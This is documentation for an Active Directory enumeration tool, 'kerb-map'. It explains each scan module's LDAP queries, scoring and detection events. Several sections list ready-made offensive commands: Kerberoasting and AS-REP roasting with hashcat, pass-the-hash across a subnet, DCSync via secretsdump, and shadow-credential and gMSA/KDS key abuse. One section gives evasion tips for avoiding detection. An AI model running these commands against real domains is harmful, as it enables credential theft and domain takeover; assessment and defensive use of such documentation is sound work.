# Module Reference

> Deep dive into every kerb-map scan module — what it queries, how it scores findings, what the output means, and the exact exploitation commands that follow.

> **Note on result completeness:** every module below ultimately calls
> `LDAPClient.query()`, which uses RFC 2696 simple paged results
> (control OID `1.2.840.113556.1.4.319`) under the hood. Domains with
> more than `MaxPageSize` (default 1000) matching objects are paged
> through transparently — counts you see in the output are the real
> totals, not silent truncations at 1000.

---

## Table of Contents

**Legacy modules** (run by default; `--all` includes them):
- [SPN Scanner](#spn-scanner)
- [AS-REP Scanner](#as-rep-scanner)
- [Delegation Mapper](#delegation-mapper)
- [User Enumerator](#user-enumerator)
- [Encryption Auditor](#encryption-auditor)
- [Trust Mapper](#trust-mapper)
- [Hygiene Auditor](#hygiene-auditor)
- [CVE Scanner](#cve-scanner)
- [Scorer](#scorer)

**v2 modules** (auto-discovered via `@register`; gated behind `--v2`):
- [DCSync Rights](#dcsync-rights)
- [Shadow Credentials](#shadow-credentials)
- [BadSuccessor (CVE-2025-53779)](#badsuccessor-cve-2025-53779)
- [ADCS Extended (ESC9 / ESC13 / ESC15)](#adcs-extended-esc9--esc13--esc15)
- [Pre-Windows 2000 Compatible Access](#pre-windows-2000-compatible-access)
- [GMSA + KDS Root Key audit (Golden dMSA prereq)](#gmsa--kds-root-key-audit-golden-dmsa-prereq)

> See also: [Plugin Contract](Plugin-Contract) for how to write a new v2 module.

---

## SPN Scanner

**Flag:** `--spn`

### What it does

The SPN scanner finds every non-computer, non-disabled, non-krbtgt domain account with a `servicePrincipalName` attribute set. These accounts are **Kerberoastable** — any authenticated domain user can request a TGS ticket for them and crack the ticket offline.

### LDAP Query

```
(&
  (servicePrincipalName=*)
  (!(objectClass=computer))
  (!(cn=krbtgt))
  (!(userAccountControl:1.2.840.113556.1.4.803:=2))
)
```

The `userAccountControl` bitflag `0x2` filters out disabled accounts — there is no value in targeting accounts that cannot authenticate.

### Attributes Collected

| Attribute | Purpose |
|---|---|
| `sAMAccountName` | Account name |
| `servicePrincipalName` | SPN list — reveals service type |
| `pwdLastSet` | Password age calculation |
| `lastLogonTimestamp` | Detects unmaintained accounts |
| `msDS-SupportedEncryptionTypes` | RC4 vs AES — critical for crack speed |
| `memberOf` | Group membership for admin detection |
| `userAccountControl` | Account flags |
| `adminCount` | Protected user indicator |
| `description` | Often contains plaintext credentials |

### Crack Score Algorithm

Each account receives a score from 0 to 100. Higher = faster/more valuable to Kerberoast.

```
Encryption type:
  RC4 allowed (enc=0 or bit 2 set)   → +40 pts
  Unknown/default enc type            → +20 pts

Password age:
  Never set                           → +15 pts
  Older than 2 years (730 days)       → +25 pts
  Older than 1 year (365 days)        → +15 pts
  Older than 6 months (180 days)      → +5 pts

Admin membership:
  adminCount=1 or admin group member  → +20 pts

Service type bonus (highest SPN type):
  MSSQLSvc, exchangeMDB               → +30-35 pts
  WSMAN, CIFS                         → +20-25 pts
  HTTP, LDAP, TERMSRV                 → +15-20 pts

Account history:
  Never logged in                     → +10 pts
```

### Reading the Output

```
Kerberoastable Accounts
Account       SPN Types    Pwd Age   RC4   Admin  Score  Description
svc_sql       MSSQLSvc     847d      YES   NO     85     SQL Service Account
backup_svc    wbem/cifs    365d      YES   YES    80     Backup administrator
svc_exchange  exchangeMDB  120d      NO    NO     35
```

- **RC4 YES** — request RC4 tickets (`-m 13100` in hashcat, cracks orders of magnitude faster than AES)
- **Admin YES** — cracking this hash gives immediate high-privilege access
- **Pwd Age 847d** — password set 847 days ago, likely weak or unchanged since provisioning
- **Description** — always read this; administrators frequently leave plaintext passwords in description fields

### Exploitation

```bash
# kerb-map identifies svc_sql as top priority
# Run the pre-filled command from the output:

GetUserSPNs.py corp.local/jsmith:Password123 \
    -request-user svc_sql \
    -outputfile svc_sql.hash

# Crack RC4 hash
hashcat -m 13100 svc_sql.hash /usr/share/wordlists/rockyou.txt
hashcat -m 13100 svc_sql.hash /usr/share/wordlists/rockyou.txt \
    -r /usr/share/hashcat/rules/best64.rule

# With GPU (much faster)
hashcat -m 13100 -d 1 svc_sql.hash /usr/share/wordlists/rockyou.txt

# If AES only (quieter but slower)
GetUserSPNs.py corp.local/jsmith:Password123 \
    -request-user svc_sql \
    -enc-type aes256 \
    -outputfile svc_sql_aes.hash
hashcat -m 19700 svc_sql_aes.hash /usr/share/wordlists/rockyou.txt
```

### Detection

| Event | ID | Description |
|---|---|---|
| TGS request | 4769 | Generated per ticket request on the DC |
| RC4 ticket | 4769 (enc 0x17) | Requesting RC4 when AES available = immediate MDI alert |

> **Evasion:** Request AES tickets. Space out requests. One request per minute looks nothing like automated Kerberoasting.

---

## AS-REP Scanner

**Flag:** `--asrep`

### What it does

Finds all enabled domain accounts with the `DONT_REQ_PREAUTH` flag (`0x400000`) set in `userAccountControl`. These accounts **do not require Kerberos pre-authentication**, meaning anyone can request an AS-REP for them without credentials. The AS-REP contains a blob encrypted with the user's password hash — crackable offline.

### Why This Exists

Pre-authentication is a security addition to Kerberos that prevents offline password cracking of the AS-REP. When disabled (usually for legacy application compatibility or accidental misconfiguration), it exposes the account to this attack.

### LDAP Query

```
(&
  (userAccountControl:1.2.840.113556.1.4.803:=4194304)
  (!(userAccountControl:1.2.840.113556.1.4.803:=2))
)
```

### Scoring

AS-REP accounts receive flat scores:
- **75** — standard account
- **90** — account is a member of an admin group (cracking immediately yields elevated access)

The score is flat because this attack requires **zero credentials** — the opportunity cost of attempting it is near zero regardless of the account.

### Exploitation

```bash
# With credentials (kerb-map found these for you)
GetNPUsers.py corp.local/jsmith:Password123 \
    -no-pass \
    -usersfile asrep_users.txt \
    -format hashcat \
    -outputfile asrep.hashes

# Without any credentials (just valid usernames)
GetNPUsers.py corp.local/ \
    -no-pass \
    -usersfile users.txt \
    -format hashcat \
    -outputfile asrep.hashes

# Crack AS-REP hash (mode 18200)
hashcat -m 18200 asrep.hashes /usr/share/wordlists/rockyou.txt
```

### Detection

Event ID **4768** is generated for every AS-REQ, but without pre-auth the timestamp cannot be validated. Modern MDI detects bulk AS-REP requests from non-DC sources.

---

## Delegation Mapper

**Flag:** `--delegation`

### What it does

Maps all three Kerberos delegation types across the domain. Delegation misconfigurations are consistently among the highest-value findings in enterprise AD assessments.

### Type 1 — Unconstrained Delegation

**LDAP filter:**
```
(&
  (userAccountControl:1.2.840.113556.1.4.803:=524288)
  (!(primaryGroupID=516))
  (!(primaryGroupID=521))
)
```

The bit `0x80000` (524288) in `userAccountControl` is `TRUSTED_FOR_DELEGATION`. Domain Controllers (primaryGroupID=516) and RODCs (521) are excluded because they legitimately have this flag.

**What to look for:**
- Computer accounts with unconstrained delegation that are **not DCs** — these are the attack targets
- User accounts with unconstrained delegation — extremely rare, almost always a misconfiguration

**Risk:** CRITICAL. Any user who authenticates to this host caches their TGT there. Combine with printerbug or PetitPotam to coerce DC authentication and extract the DC's TGT.

### Type 2 — Constrained Delegation

**LDAP filter:**
```
(msDS-AllowedToDelegateTo=*)
```

Additionally checks `userAccountControl` bit `0x1000000` (TRUSTED_TO_AUTH_FOR_DELEGATION) which enables protocol transition (S4U2Self).

**With Protocol Transition (HIGH risk):** The account can impersonate any user to the listed services without that user ever authenticating first.

**Without Protocol Transition (MEDIUM risk):** Only users who actually authenticate can be delegated — still useful but requires a real authentication event.

### Type 3 — Resource-Based Constrained Delegation (RBCD)

**LDAP filter:**
```
(msDS-AllowedToActOnBehalfOfOtherIdentity=*)
```

This attribute lives on the **target** object. If it's set, someone has already configured RBCD pointing to this computer. The question is: do you control the source account in the RBCD relationship?

If you have `GenericWrite` over a computer object (identified by BloodHound), you can **write** this attribute yourself to create a new RBCD relationship.

### Output Interpretation

```
Unconstrained Delegation (2 hosts):
  WEBSERVER01$  [computer]  webserver01.corp.local
  APPSERVER02$  [computer]  appserver02.corp.local

Constrained Delegation (1 account):
  svc_iis  (S4U2Self ENABLED)
  → cifs/fileserver.corp.local
  → http/intranet.corp.local

RBCD Configured (1 target):
  WORKSTATION15$  workstation15.corp.local
  (check who has GenericWrite over this object)
```

---

## User Enumerator

**Flag:** `--users`

### What it does

Performs broad passive enumeration of users, policies, and domain configuration. All queries are read-only LDAP. Generates no Kerberos traffic, no RPC connections.

### Sub-checks

#### Privileged Users (adminCount=1)

```
LDAP filter: (&(objectClass=user)(adminCount=1)(!(userAccountControl:...disabled)))
```

`adminCount=1` means the account was **at some point** added to a protected group (Domain Admins, Backup Operators, etc.). This flag is set by SDProp but is **never automatically removed**. This is how you find "shadow admins" — accounts that were in a privileged group, were removed, but still retain elevated ACLs due to SDProp.

For each privileged user, kerb-map checks:
- `PASSWORD_NEVER_EXPIRES` flag — high-value target (password may be old and weak)
- Group membership — which protected groups they belong to

#### Stale Accounts

Accounts with `lastLogonTimestamp` before approximately 2020. These are often forgotten, unmaintained service accounts or former employee accounts with weak or default passwords.

```
Threshold: Windows FILETIME 132000000000000000 (~2019-11-18)
```

#### Password Policy

Reads domain password policy and flags weaknesses:

| Check | Risk |
|---|---|
| `minPwdLength < 8` | Weak passwords permitted |
| `lockoutThreshold = 0` | Password spraying unrestricted |
| Complexity disabled | Dictionary attacks more effective |
| Reversible encryption | Plaintext password recovery possible |
| Passwords never expire | Likely stale, weak passwords |

**No lockout policy** is a CRITICAL finding. kerb-map adds an immediate password spray entry to the priority table when this is detected.

#### DnsAdmins

Members of the DnsAdmins group can configure the DNS service to load an arbitrary DLL from a UNC path. Since DNS runs as SYSTEM on Domain Controllers, this is a direct privilege escalation path.

kerb-map resolves each member DN to a `sAMAccountName` for the output.

#### Domain Trusts

Reads all `trustedDomain` objects and checks:

| Check | Risk |
|---|---|
| SID filtering disabled (`trustAttributes & 0x40 = 0`) | HIGH — SID history injection across trust |
| Bidirectional trust | Lateral movement between domains |
| Forest trust | Wider impact radius |

**SID filtering disabled** means an attacker with DA in one domain can craft a TGT with SID history entries from the trusted domain, gaining access to resources in the trusted domain.

#### LAPS Status

Queries for the presence of `ms-Mcs-AdmPwd` on any computer object. If LAPS is not deployed, all workstations likely share the same local Administrator password — a single credential compromise becomes lateral movement everywhere.

```
LAPS not detected → all machines may share local admin password
→ Immediately try local admin hash against all hosts:
nxc smb 192.168.1.0/24 -u Administrator -H <LOCAL_ADMIN_HASH> --local-auth
```

---

## Encryption Auditor

**Flag:** `--encryption`

### What it does

Audits Kerberos encryption type configuration across all domain accounts and Domain Controllers. Weak encryption (RC4/DES) enables faster offline cracking and downgrade attacks.

### LDAP Query

Queries `msDS-SupportedEncryptionTypes` for all enabled user accounts and all DCs (`userAccountControl` bit 8192).

### Checks

| Check | Condition | Risk |
|---|---|---|
| RC4-only accounts | `enc=0` or RC4 set without AES | HIGH |
| DES accounts | DES-CBC-CRC or DES-CBC-MD5 enabled | CRITICAL |
| Weak DCs | DC supports RC4 or has no explicit AES | HIGH |

### Scoring

All findings feed into the priority scorer:
- Weak DCs score **65** (HIGH)
- DES accounts score **60** (HIGH)

### Detection

Pure LDAP reads. Event 1644 only if LDAP diagnostic logging is enabled. No MDI detection.

---

## Trust Mapper

**Flag:** `--trusts`

### What it does

Enumerates all domain trusts and assesses their risk based on direction, type, SID filtering status, and encryption.

### LDAP Query

```
(objectClass=trustedDomain)
```

**Attributes:** `name`, `trustDirection`, `trustType`, `trustAttributes`, `securityIdentifier`

### Risk Assessment

| Configuration | Risk | Why |
|---|---|---|
| Forest trust + SID filtering OFF | CRITICAL | SID history injection across forest boundary |
| Bidirectional + no SID filtering | HIGH | Pivot path with SID history abuse |
| Bidirectional trust | MEDIUM | Pivot possible if partner domain compromised |
| RC4 encryption on trust | LOW | Weak encryption |

### Scoring

| Finding | Score | Severity |
|---|---|---|
| Forest trust, no SID filter | 90 | CRITICAL |
| Bidirectional, no SID filter | 75 | HIGH |

### Detection

Pure LDAP reads. Event 1644 only if LDAP diagnostic logging is enabled. No MDI detection.

---

## Hygiene Auditor

**Flag:** `--hygiene`

### What it does

Audits the defensive posture of the domain — the things that turn a hardened
environment into a soft target even when no single CVE is present. Pure LDAP,
no RPC. Every check is a passive read against the directory.

### Sub-checks

| Check | What it flags |
|---|---|
| **krbtgt password age** | krbtgt has not been rotated in >180 days. Operators who already exfiltrated the krbtgt hash can mint Golden Tickets indefinitely. |
| **LAPS coverage** | Percentage of domain-joined computers with `ms-Mcs-AdmPwd` populated. Sub-90% coverage is reported. |
| **AdminSDHolder orphans** | Accounts with `adminCount=1` that are no longer in any protected group — the SDProp ACL pin is permanent, so they keep the AdminSDHolder ACL even after demotion. |
| **FGPP audit** | Fine-Grained Password Policy coverage on privileged accounts. Flags when DAs / EAs are not covered by a stronger policy than the default domain policy. |
| **SID History** | Any account with `sIDHistory` populated — checks for legitimate trust migration vs. malicious injection (see [Module Reference — Trust Mapper](#trust-mapper)). |
| **Credential exposure** | Passwords stored in plaintext in `description`, `comment`, or `info` LDAP fields (regex match on common patterns: `pw`, `pass`, `pwd`, plus 8+ printable chars). |
| **Primary group abuse** | Accounts whose `primaryGroupID` points at a privileged group (519/512/518/516) instead of the canonical `Domain Users`. Often a stealth-persistence trick. |
| **Stale computers** | Domain-joined computers with `lastLogonTimestamp` older than the configured threshold. Each one is an attack-surface footprint nobody reviews. |
| **Privileged group breakdown** | Member counts for Domain Admins, Enterprise Admins, Schema Admins, Account Operators, Backup Operators, Server Operators, Print Operators. Anything beyond the documented baseline is flagged. |
| **Service account hygiene** | Accounts with SPNs whose passwords have not been rotated in years, or where `pwdNeverExpires` is set. Each one is a perpetually-Kerberoastable credential. |

### LDAP Query

A handful of focused queries — no recursive group walks, no wildcard expansion:

- `(&(objectClass=user)(adminCount=1))` for AdminSDHolder pins
- `(objectClass=msDS-PasswordSettings)` for FGPP objects
- `(sIDHistory=*)` for SID-history accounts
- `(|(description=*pass*)(description=*pwd*)(description=*pw=*))` plus regex for credential exposure
- `(primaryGroupID=519)` etc. for primary-group abuse

Total queries: roughly 12, all `SUBTREE` scope from the domain root or
`CN=System,DC=…` for FGPP.

### Reading the Output

```
HYGIENE — Defensive Posture Audit
─────────────────────────────────
  ⚠  krbtgt password age:        421 days  (rotate ≤180 days)
  ⚠  LAPS coverage:              68 / 142 computers (47.9%)
  ✓  AdminSDHolder orphans:      0
  ⚠  FGPP coverage:              Privileged accounts NOT covered by stronger FGPP
  ⚠  SID History entries:        2 accounts
  ⚠  Credential exposure:        3 accounts (passwords in description field)
  ✓  Primary group abuse:        0
  ⚠  Stale computers:            18 (no logon in 180+ days)
  ✓  Privileged group breakdown: within baseline
  ⚠  Service account hygiene:    4 accounts (SPN + ancient password)
```

### Scoring

Hygiene findings are downstream of CVE/Kerberoast findings on the priority
table — they describe defensive gaps rather than direct attack paths. They
still surface in JSON / SQLite output and are correlated by the Scorer
(e.g. an account flagged for both Kerberoast AND service-account hygiene
gets a higher priority because the credential is both crackable AND
unlikely to ever be rotated).

### Detection

Pure LDAP enumeration. The same 1644 event noise as the rest of kerb-map.
No event distinguishes "hygiene audit" from "kerb-map ran".

### Why It's Worth Running Every Time

The CVE checks tell you what's *exploitable today*. The hygiene auditor
tells you what's *been broken for years and nobody noticed* — krbtgt that
has not been rotated since the domain was built, the AdminSDHolder pin on
the user who got demoted in 2019, the description field that says
"Win2019! - rotate quarterly" but was last touched in 2021. These are the
findings that survive every patch cycle.

---

## CVE Scanner

**Flag:** `--cves`
**Aggressive RPC probes:** `--aggressive`

See the dedicated [CVE Detection](CVE-Detection) wiki page for full per-CVE documentation including detection methods, exploitation steps, and remediation.

### Quick Reference

| CVE | Name | Method | Aggressive? |
|---|---|---|---|
| CVE-2021-42278/42287 | noPac | LDAP only | No |
| ESC1-ESC8 | AD CS | LDAP only | No |
| CVE-2014-6324 | MS14-068 | LDAP indicator | No |
| MS14-025 | GPP Passwords | LDAP | No |
| CVE-2020-17049 | Bronze Bit | LDAP | No |
| CVE-2022-26923 | Certifried | LDAP | No |
| — | LDAP Signing | Connection analysis | No |
| CVE-2020-1472 | ZeroLogon | Netlogon RPC | Yes |
| CVE-2021-34527 | PrintNightmare | RPC \pipe\spoolss | Yes |
| CVE-2021-36942 | PetitPotam | RPC LSARPC | Yes |

---

## Scorer

**Runs automatically after all modules complete.**

### What it does

The scorer is the layer that makes kerb-map operationally useful rather than just a data dump. It takes all module output, assigns priority scores to each finding, cross-correlates them, and produces a unified ranked attack path list.

### Scoring Table

| Finding | Base Score | Adjustments |
|---|---|---|
| CVE — CRITICAL | 98 | None |
| Unconstrained Delegation | 95 | None — always critical |
| Trust Abuse (forest, no SID filter) | 90 | Forest trust, SID filtering disabled |
| AS-REP + admin group | 90 | +15 for admin membership |
| DnsAdmins member | 88 | None |
| Password spray (no lockout) | 85 | None |
| CVE — HIGH | 85 | None |
| Constrained Deleg S4U2Self | 80 | Protocol transition required |
| AS-REP standard | 75 | Base |
| Trust abuse (bidir, no SID filter) | 75 | Bidirectional, SID filtering disabled |
| SPN Kerberoast | 0–100 | Dynamic (see SPN Scanner) |
| RBCD | 70 | Base |
| Weak DC Encryption | 65 | RC4/no AES on DC |
| DES Account | 60 | DES enabled on account |

### Priority Table Output

```
⚡ Priority Attack Paths

#  Target          Attack                    Sev       Score  Reason                         Next Step
1  WEBSERVER01$    Unconstrained Deleg       CRITICAL  95     Any auth user hands over TGT   python printerbug.py corp.local/user...
2  svc_sql         Kerberoast                CRITICAL  85     RC4 allowed | password 847d    GetUserSPNs.py ... -request-user svc_sql
3  helpdesk01      AS-REP Roast              HIGH      75     Pre-auth disabled              GetNPUsers.py ... -no-pass
4  Domain Ctrlr    noPac (CVE-2021-42278)    CRITICAL  98     MachineAccountQuota=10         python noPac.py corp.local/...
```

### Next Step Generation

The scorer fills in account names and domain details in pre-formatted commands so you can copy-paste directly into your terminal. It uses the actual account names discovered during enumeration, not placeholders.

### Deduplication

Findings are deduplicated by `(target, attack)` key — if both the delegation mapper and the CVE scanner flag the same issue from different angles, only one entry appears in the output.

---

# v2 modules (since v2.0)

> All v2 modules use the [Plugin Contract](Plugin-Contract): subclass
> `Module`, set `name`/`flag`/`description`/`category`, decorate with
> `@register`, implement `scan(ctx) -> ScanResult`. The CLI auto-discovers
> them when invoked with `--v2` — no per-module wiring in `cli.py`.
>
> Every v2 finding carries a MITRE ATT&CK technique ID, a `data` dict
> with the SIDs / DNs needed to attach BloodHound CE custom edges, and
> a `next_step` string with placeholders ready for kerb-chain
> substitution.

---

## DCSync Rights

**Flag:** `--v2` (auto-included; can be selected alone via `--only-flag dcsync` once that lands)

### What it does

The single biggest defensive check missing from kerb-map until v2.0 — closes
brief §4.2. Walks `nTSecurityDescriptor` on the domain root and flags every
principal that holds **both**:

- `DS-Replication-Get-Changes` (extended-right GUID `1131f6aa-9c07-11d1-f79f-00c04fc2dcd2`)
- `DS-Replication-Get-Changes-All` (`1131f6ad-9c07-11d1-f79f-00c04fc2dcd2`)

Anyone holding both can run `secretsdump.py -just-dc-ntlm` and dump every
NTDS hash in the domain without ever touching a DC. Domain Controllers hold
these via the well-known `Domain Controllers` group; **anyone else** with
both is either a Tier-0 admin by design, an old service account that was
over-privileged once and never cleaned up, or a backdoor.

### LDAP query

A single `objectClass=domainDNS` query against the domain root, with the
**SD-flags control** (OID `1.2.840.113556.1.4.801`, SDFlags = `0x07`). Without the control the DC strips the descriptor on the way out and the scan silently sees zero ACEs.

### Severity bucketing

| Condition | Severity | Priority |
|---|---|---|
| Non-default principal with **both** Get-Changes + Get-Changes-All | CRITICAL | 95 |
| Non-default principal with **one of two** rights only | HIGH | 75 |
| Domain Controllers / Domain Admins / Enterprise Admins / BUILTIN\Administrators | (suppressed — appears in raw output, not findings) | — |

### MITRE

`T1003.006` (OS Credential Dumping: DCSync).

### BloodHound CE edge

`KerbMapDCSyncBy` — source = principal SID, target = domain SID.

### `next_step`

```text
secretsdump.py -just-dc-ntlm <domain>/<sam>:<pass>@<dc_ip>
```

`<pass>` is a kerb-chain placeholder; the `secretsdump-via-dcsync` play in
the bundled `standard.yaml` substitutes it from captured loot.

---

## Shadow Credentials

### What it does

Detects the [Whisker](https://github.com/eladshamir/Whisker) attack-path —
brief §4.1. Two complementary checks, each one LDAP query:

1. **Inventory pass:** `(msDS-KeyCredentialLink=*)` across the directory.
   Every account whose key-credential link is populated. On a clean
   enterprise this is Windows Hello for Business workstations and *nothing
   else*; a populated value on a service account or Tier-0 user is a
   high-fidelity Whisker IOC.
2. **ACL audit pass:** for every `adminCount=1` enabled user, walk the
   DACL and flag non-well-known principals with `WriteProperty(msDS-KeyCredentialLink schema GUID 5b47d60f-6090-40b2-9f37-2a4de88f3063)`,
   `GenericWrite`, or `GenericAll`. Anyone in this set can attach a key,
   PKINIT for the target's TGT, and pull the target's NT hash.

### Severity bucketing

| Condition | Severity | Priority |
|---|---|---|
| Privileged account (Domain Admins / EA / Schema / Account Ops / Backup Ops) **with** populated key trust | CRITICAL | 90 |
| Workstation (computer + Windows 10) with key trust | INFO | 10 (downranked — likely benign WHfB) |
| Other account with populated key trust | HIGH | 70 |
| Non-well-known principal with `WriteProperty(KeyCredentialLink)` on a Tier-0 target | CRITICAL | 92 |

### MITRE

`T1556.007` (Modify Authentication Process: Hybrid Identity).

### BloodHound CE edge

`KerbMapAddKeyCredentialLink` — source = writer SID, target = victim DN.

### `next_step`

```text
# Inspect the populated keys
pywhisker.py -d <domain> -u <op_user> -p <pass> --target <victim> --action list

# (For the write-ACL finding) Add a key, then PKINIT for the hash
pywhisker.py -d <domain> -u <writer> -p <pass> --target <victim> --action add
gettgtpkinit.py -cert-pfx <victim>.pfx -pfx-pass <pfx_pass> <domain>/<victim> <victim>.ccache
```

---

## BadSuccessor (CVE-2025-53779)

### What it does

Akamai's July 2025 dMSA abuse on Server 2025 domains. Write permission
on **any** OU is sufficient to escalate to Domain Admin via:

1. Create a new `msDS-DelegatedManagedServiceAccount` in the writable OU.
2. Set `msDS-ManagedAccountPrecededByLink` → a Domain Admin.
3. Authenticate as the dMSA — the KDC merges the predecessor's PAC into the dMSA's TGT.

### Functional-level gate

The whole module returns `applicable=false` on pre-Server-2025 domains
(functional level < 10). dMSA objects don't exist there, and flagging
"BadSuccessor possible" on a 2019 domain is just noise.

### Two checks

1. **Existing dMSA inventory** — `(objectClass=msDS-DelegatedManagedServiceAccount)`.
   For each, resolve `msDS-ManagedAccountPrecededByLink` and check if the
   predecessor has `adminCount=1` or is a member of Domain/Enterprise/Schema/etc. Admins.
2. **OU CreateChild audit** — walk every OU + container DACL, flag non-well-known
   principals with `GenericAll`/`GenericWrite`/`WriteDAC`/`WriteOwner` or
   `CreateChild` scoped to the dMSA class GUID `0feb936f-47b3-49f2-9386-1dedc2c23765`.

### Severity bucketing

| Condition | Severity | Priority |
|---|---|---|
| Existing dMSA with privileged predecessor (= staged attack) | CRITICAL | 98 |
| Non-default principal with CreateChild on an OU | HIGH | 88 |

### MITRE

`T1078.002` (Domain Accounts).

### BloodHound CE edges

- `KerbMapBadSuccessor` — source = dMSA DN, target = predecessor DN
- `KerbMapCanCreateDMSA` — source = principal SID, target = OU DN

### Reference

- Akamai (Yuval Gordon): [Abusing dMSA for Privilege Escalation in Active Directory](https://www.akamai.com/blog/security-research/abusing-dmsa-for-privilege-escalation-in-active-directory)
- `Get-BadSuccessorOUPermissions.ps1` — Akamai's reference defender script

---

## ADCS Extended (ESC9 / ESC13 / ESC15)

### What it does

Closes brief §2.3. The legacy `cves/adcs.py` module covers ESC1/2/3/8;
this v2 module adds the three ADCS attack paths that emerged in 2024–2026:

#### ESC9 — `CT_FLAG_NO_SECURITY_EXTENSION` (`msPKI-Enrollment-Flag` bit `0x80`)

Template skips the `szOID_NTDS_CA_SECURITY_EXT` extension that Microsoft
added in the May 2022 ADCS hardening. Operator with `WriteProperty(UPN)`
on a target → swap UPN to admin's, enrol, revert, auth as admin.

#### ESC13 — `msDS-OIDToGroupLink`

Template's `msPKI-Certificate-Policy` OID maps to a privileged AD group
via the OID container's `msDS-OIDToGroupLink`. Anyone who enrols receives
that group's PAC SID on Kerberos auth.

#### ESC15 / EKUwu (CVE-2024-49019)

V1 templates (`msPKI-Template-Schema-Version=1`) accept attacker-supplied
Application Policies in the CSR, overriding template EKUs. Patched April
2024 but defenders still need the inventory to confirm CA build.

### Implementation

One LDAP query against the Configuration NC's `pKICertificateTemplate`
class plus one ACL pass per template. ESC9/13/15 all reuse the same
enrolment-trustee set, so the module costs one extra round-trip vs.
the legacy ADCS module — not three.

### Severity bucketing

| Finding | Severity | Priority | Notes |
|---|---|---|---|
| ESC9 (no-security-ext + publicly enrolable) | HIGH | 82 | Conditional on UPN-write target |
| ESC13 (OID linked to privileged group + publicly enrolable) | CRITICAL | 92 | Direct PAC-SID injection |
| ESC15 (v1 + publicly enrolable) | HIGH | 80 | Patched April 2024 — inventory matters |

### MITRE

`T1649` (Steal or Forge Authentication Certificates).

### BloodHound CE edges

- `KerbMapEsc9` — source = template DN, target = domain SID
- `KerbMapEsc13LinkedTo` — source = template DN, target = linked group SID (one edge per linked group)
- `KerbMapEsc15` — source = template DN, target = domain SID

### Reference

- TrustedSec: [EKUwu — Not Just Another AD CS ESC](https://trustedsec.com/blog/ekuwu-not-just-another-ad-cs-esc)
- SwissKy: [InternalAllTheThings — AD CS ESC reference](https://swisskyrepo.github.io/InternalAllTheThings/active-directory/ad-adcs-esc/)

---

## Pre-Windows 2000 Compatible Access

### What it does

Closes brief §4.4. Microsoft still pre-populates fresh installs of Server
2022/2025 with `Authenticated Users` already inside `BUILTIN\Pre-Windows
2000 Compatible Access` (`S-1-5-32-554`). That makes RID cycling, `net
user /domain`, and full-directory user/group enumeration trivial for
*any* authenticated principal.

### Severity bucketing

| Member of the group | Severity | Priority |
|---|---|---|
| `Anonymous Logon` (`S-1-5-7`) | CRITICAL | 95 |
| `Authenticated Users` / `Everyone` | HIGH | 78 |
| Any non-default principal | MEDIUM | 55 |
| **Compound:** dsHeuristics char 7 = `2` AND Auth Users / Everyone present | CRITICAL | 96 |

The compound finding is the worst case — the dsHeuristics flag enables
anonymous LDAP binds (MS-ADTS §3.1.1.4.5), which combined with permissive
Pre-Win2k membership yields full unauthenticated directory reads.

### MITRE

`T1087.002` (Account Discovery: Domain Account).

### BloodHound CE edges

- `KerbMapPreWin2kMember` — source = member SID, target = `S-1-5-32-554`
- `KerbMapAnonymousLdapEnabled` — source = `S-1-5-32-554`, target = domain SID (compound finding only)

### Reference

- Semperis: [Security Risks of Pre-Windows 2000 Compatibility on Windows 2022](https://www.semperis.com/blog/security-risks-pre-windows-2000-compatibility-windows-2022/)
- MS-ADTS §3.1.1.4.5 (the dsHeuristics string)

---

## GMSA + KDS Root Key audit (Golden dMSA prereq)

### What it does

Three checks bundled into one module. Closes brief §4.3 and adds the
Semperis Golden dMSA detection from July 2025.

1. **KDS root key audit** — walks `(objectClass=msKds-ProvRootKey)`
   under the Configuration NC and parses each key's DACL. Domain
   Controllers (RID 516) + LocalSystem (`S-1-5-18`) are expected
   readers; **anyone else** with read access is the Golden dMSA
   prerequisite. With a readable KDS root + the ~1024 possible
   ManagedPasswordId structures, an attacker can compute any
   gMSA / dMSA password offline.
2. **gMSA inventory** — every `msDS-GroupManagedServiceAccount`,
   parsing `msDS-GroupMSAMembership` SD to list who can legitimately
   retrieve the password. Non-default readers = HIGH finding.
3. **dMSA inventory** — every `msDS-DelegatedManagedServiceAccount`
   listed in raw output (the BadSuccessor module covers the
   predecessor-link finding logic; this completes the visibility
   picture).

### Severity bucketing

| Finding | Severity | Priority |
|---|---|---|
| Non-default reader on a KDS root key | CRITICAL | 97 |
| Non-default reader of a specific gMSA's password | HIGH | 82 |

KDS-key findings are **collapsed per key** — multiple extra readers on
the same key produce ONE finding listing all of them, not N noisy
findings.

### MITRE

`T1098.001` (Account Manipulation — gMSA password derivation).

### BloodHound CE edges

- `KerbMapKdsReadable` — source = reader SID, target = KDS key CN (one edge per reader)
- `KerbMapGmsaReader` — source = reader SID, target = gMSA sAMAccountName (one edge per reader)

### `next_step`

```text
# Verify the KDS read works as one of the listed principals
python3 GoldenDMSA.py -d <domain> -dc-ip <dc> -u <listed_principal> -p <pass> --list-keys

# For gMSA password retrieval when our cred matches a non-default reader
python3 -m gMSADumper -u <reader> -p <pass> -d <domain>
```

### Reference

- Semperis (July 2025): [Critical Golden dMSA Attack in Windows Server](https://thehackernews.com/2025/07/critical-golden-dmsa-attack-in-windows.html)
- Reference tool: [Semperis/GoldenDMSA](https://github.com/Semperis/GoldenDMSA)
